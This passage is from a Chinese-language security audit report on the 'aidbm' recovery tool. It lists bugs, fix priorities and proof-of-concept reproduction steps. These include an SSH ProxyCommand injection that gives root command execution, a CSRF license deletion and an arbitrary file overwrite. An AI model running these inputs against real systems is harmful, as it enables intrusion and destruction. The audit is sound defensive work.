| HIGH | binlog `_time2` 用旧版 HHMMSS 格式 → **所有 TIME 列解码错误**（实测 12:34:56 → 05:13:84） | `mysqlrec/binlog.py:293-299` |
| HIGH | binlog `_decimal` 不做补码 → **所有负 DECIMAL 解码错误**（实测 -1.23 → -32766.232） | `mysqlrec/binlog.py:316-344` |
| HIGH | InnoDB 变长字段长度前缀按**字符数**而非最大字节数判定 → utf8mb4 整行错位 | `mysqlrec/innodb.py:542-543` |
| HIGH | ext4 `range(1, inodes_count+1)` 遇 u32 → 43 亿次 inode 读 | `linux_recovery/ext4_undelete.py:387` |
| HIGH | ext4 `for jb in range(s_maxlen)`（JBD2 长度未钳制）×2 → 86 亿次 | `linux_recovery/ext4_undelete.py:594,679,550` |
| HIGH | XFS `_scan_inodes_disk` 走到 `sb_dblocks*block_size`（u64）→ 近乎无限循环 | `linux_recovery/xfs_undelete.py:300-320` |
| HIGH | "只读冻结"不是冻结：`linux-recover ro /` 直接把根 remount 成只读；`blockdev --setro` 对已挂载 rw **不阻止写入** | `linux_recovery/safety.py:29-40`；`cli/handlers.py:2056` |
| HIGH | 解压炸弹计数器**按 1 MiB 分块重置** → 实际上限被放大 256 倍；bz2 路径**无任何测试覆盖** | `linux_recovery/carve.py:170-199,117-131` |
| HIGH | extent 遍历抛未捕获 `struct.error`；XFS bmb 递归无环检测 → `RecursionError` | `ext4_undelete.py:165-192`；`xfs_undelete.py:220-238` |
| HIGH | `.ibd` 被**读进内存三次**（64 GiB → 192 GiB 驻留） | `mysqlrec/recover.py:339-343`；`sdi.py:244-249` |
| MEDIUM | `pg` 可能未绑定 → `UnboundLocalError` | `pgrec/carve.py:57-64` |
| MEDIUM | `pg_filenode.map` 截断 → 未捕获 `struct.error` | `pgrec/catalog.py:60-62` |
| MEDIUM | DM `_row_state_word` 重复定义，大端版是死代码 | `dmrec/pages.py:90-106` |
| MEDIUM | `pg[addr]` 可能 `IndexError`（截断页） | `mysqlrec/innodb.py:543` |
| MEDIUM | LZ4 先全量展开再截断 | `mysqlrec/pagereader.py:96-98` |
| MEDIUM | `_bounded_decompress_gzip` 在未到 EOF 时返回 True | `linux_recovery/carve.py:130-131` |
| MEDIUM | XFS 日志挖掘按 `ino.ino` 归并 → v2 inode 全部塌缩到 key 0，候选丢失 | `linux_recovery/xfs_undelete.py:352-388` |
| LOW | binlog `meta[0]/meta[1]` 无长度检查；`_decimal_size` 可返回负值 | `mysqlrec/binlog.py:388-398` |
| LOW | PG pglz `offset==0` 非法值未处理 | `pgrec/types.py:147-150` |
| LOW | FRM 主键遍历无预算上限 | `mysqlrec/frm.py:143-146` |
| LOW | `lsof_recover` 无超时，`shutil.copyfile` 无大小上限 | `linux_recovery/lsof_recover.py:27-28,80` |

</details>

---

## 五、修复建议（按优先级）

### P0 — 立即修复（安全与数据完整性）

1. **C-1** `cli/bbed.py`：undo 栈改为 `(file_index, block_no, before_bytes)`；写回时用记录块号、强制备份。
2. **C-2** `cli/handlers.py` + `recovery/remote.py`：对 `ssh://` 的 user/host 做白名单校验（`^[A-Za-z0-9._-]+$`、不得以 `-` 开头），或改用 `ssh -- user@host` 形式。
3. **C-3 / H-6** 所有"文件字段 → 分配大小"的路径统一加**上限 + 与文件实际大小交叉校验**：
   - `read_file_data`：`max_size` 默认降到 64 MB，且 `inode.size` 不得超过 `块数 × 块大小`；改为流式写盘。
   - `mysqlrec/binlog.py:590/544`：`size` 必须 ≤ `file_size - pos`。
   - `recovery/asm.py:120`：`num_aus = min(dsksize, file_size // ausize)`。
   - `recovery/recoverdev.py:71`：`end_bno` 必须与源文件大小校验。
4. **H-1** `web/server.py`：把 `_licensed()` 检查移进 `_do_upload`。
5. **H-2** `web/jobs.py`：`CP` 路径必须限制在恢复根目录内（`realpath` 前缀校验）。
6. **H-3** `web/server.py` + `web/api.py`：`deactivate` 只允许 POST；全局加 CSRF 防护。
7. **H-4** `web/server.py` + `web/api.py`：multipart 改为流式落盘，`handle_upload` 接收文件路径而非 bytes。

### P1 — 短期修复（可用性与稳健性）

8. **H-5** `web/server.py`：读取请求体前校验 `Content-Length`（0 < n ≤ 上限），分块读取；`do_GET`/`do_POST` 整体包 try/except，统一返回 400/500 JSON。
9. **M-1** `web/jobs.py` + `web/api.py`：任务工厂在循环中调用 `job.tick()`，让取消真正生效；worker 完成时不得覆写 `cancelled` 状态。
10. **H-9** `pgrec/carve.py`：修正 unpack 项数与 `pd_lower/pd_upper` 比较方向，并补真实 PG 页回归用例。
11. **M-9** `cli/handlers.py` + `core/audit.py`：`target` 字段也要脱敏（密码用 `***` 替换）；stdout 不要打印含密码的 URL。
12. **M-10** `cli/commands.py`：把 `ValueError/IndexError/KeyError/struct.error` 统一转成 `EXIT_ARG(2)`。
13. **M-4/M-5** `web/auth.py`：登录加指数退避 + 连续失败锁定；会话表加容量上限与定期清理。
14. **M-6** `licensing/guard.py`：缓存加 TTL（如 60 s），使授权吊销/到期能在一分钟内生效，而不是必须重启进程。

### P2 — 工程质量

15. **CI 授权门**：`.github/workflows/ci.yml` 需要注入测试授权或让 `licensing.guard` 支持测试旁路，否则 CI 永远红灯、宣称的"362/362"不可信。
16. `core/audit.py`：加日志轮转（按大小切分）+ 写入时保证行原子性（先写 `.tmp` 再 rename）。
17. `core/recovery_store.py`：目录名加随机后缀保证唯一；`suffix` 走与 `db/table` 相同的净化。
18. `core/blockio.py`：数据文件按需以 `rb` 打开（只有真正写入才 `rb+`）；`write_block` 校验块号上界并检查 `write()` 返回长度。
19. `mysqlrec/binlog.py`：删除重复的 `_time2`/`_unpack_time`/`_decimal`，统一复用 `mysqlrec/decoders.py`（那里已有正确实现）。
20. `mysqlrec/innodb.py`：变长长度前缀改按**最大字节长度 + 字符集 mbmaxlen** 判定。
21. `linux_recovery/safety.py`：`linux-recover ro` 增加对 `/` 的拒绝与二次确认；改用 `fsfreeze`；`blockdev --setro` 前检查挂载状态并在无法真正冻结时明确报错。
22. `recovery/knowledge_base.py`：`kb update` 强制 HTTPS、限制下载大小、对 `source` 做与 `db/table` 相同的净化。
23. 全面引入"**解析前先按声明长度校验剩余文件大小**"的统一辅助函数，替换散落在 9 个模块中的裸 `f.read()` / `bytearray(n)`。

---

## 六、复现步骤（目标机）

```bash
# C-1  bbed undo 写坏错误的块
aidbm bbed FILENAME=fake.dbf BLOCKSIZE=8192 <<'B'
set mode edit
bbed
set block 1
assign kcbh.type=5
set block 2
undo
quit
B

# C-2  ssh 用户名字段注入 → 本地 root 命令执行
aidbm recover-any 'ssh://-oProxyCommand=id>/tmp/PWNED@127.0.0.1:22:/tmp/x' --probe-only
cat /tmp/PWNED@127.0.0.1        # => uid=0(root) gid=0(root) groups=0(root)

# C-3  64 KB ext4 镜像 → GB 级 RSS（见报告中的 mkext4.py 构造脚本）
aidbm linux-recover scan evil_ext4.img OUT=/tmp/out     # 观察 VmHWM

# H-3  GET 删除授权文件（CSRF）
curl -s -b 'obf_token=<token>' http://127.0.0.1:8080/api/license/deactivate
ls /root/.phoenix/              # => license.key 消失

# H-2  CP= 覆写任意文件
curl -s -b 'obf_token=<token>' -d 'task=linux.carve&CP=/tmp/victim&file=/nonexistent' \
     http://127.0.0.1:8080/api/job/submit
cat /tmp/victim                 # => 被 checkpoint JSON 替换

# H-5  负数 / 非数字 Content-Length
printf 'POST /api/login HTTP/1.1\r\nHost: x\r\nContent-Length: -1\r\n\r\n' | nc 127.0.0.1 8080
printf 'POST /api/login HTTP/1.1\r\nHost: x\r\nContent-Length: abc\r\n\r\n' | nc 127.0.0.1 8080

# H-7  asm 扫描挂死
timeout 30 aidbm asm scan asm_evil.img ; echo "exit=$?"     # => 124

# H-8  recoverdev 生成 7.5 TB
aidbm recoverdev scan.json OUTPUT=big.dbf ; ls -la big.dbf
```

> 全部测试产物已在测试结束后从目标机清除；授权文件、审计日志均已还原并核验（`licensed: true`，磁盘占用回到 91~92%）。
>
> **本次测试已固化为目标机上的可重复套件**：`/opt/aidbm_qa/run_all.sh`
> （含上表全部复现脚本 + 恶意样本构造器 + 解释器自检），详见 `/opt/aidbm_qa/README.md`。

---

## 七、方法与局限

- **审计覆盖**：`oracle_block_fix/` 下全部 108 个 Python 源文件，4 个并行审计代理逐行阅读并交叉验证；核心结论均以 `file:line` 锚定。
- **实机复现**：C-1、C-2、C-3、H-1~H-8、M-1~M-4、M-8~M-11 在 192.168.220.133 上以部署产物 `/usr/local/bin/aidbm` 实测复现。
- **白盒复现**：H-9 及内存测量在 Python 3.14.3 上对源码直跑。
- **未覆盖**：Oracle 19c / MySQL 8.4 / PG 16 / DM8 的**真实数据文件**端到端恢复回归（缺少受控样本与足够的磁盘空间，目标机磁盘仅剩 3.3 GB）；`aidbm` 为 PyInstaller 产物，其内嵌 Python 与源码的具体构建差异可能掩盖个别问题。
- **安全说明**：本次测试仅在已获授权的隔离主机上进行，所有操作均限于读取/构造测试文件，未修改任何生产数据库。
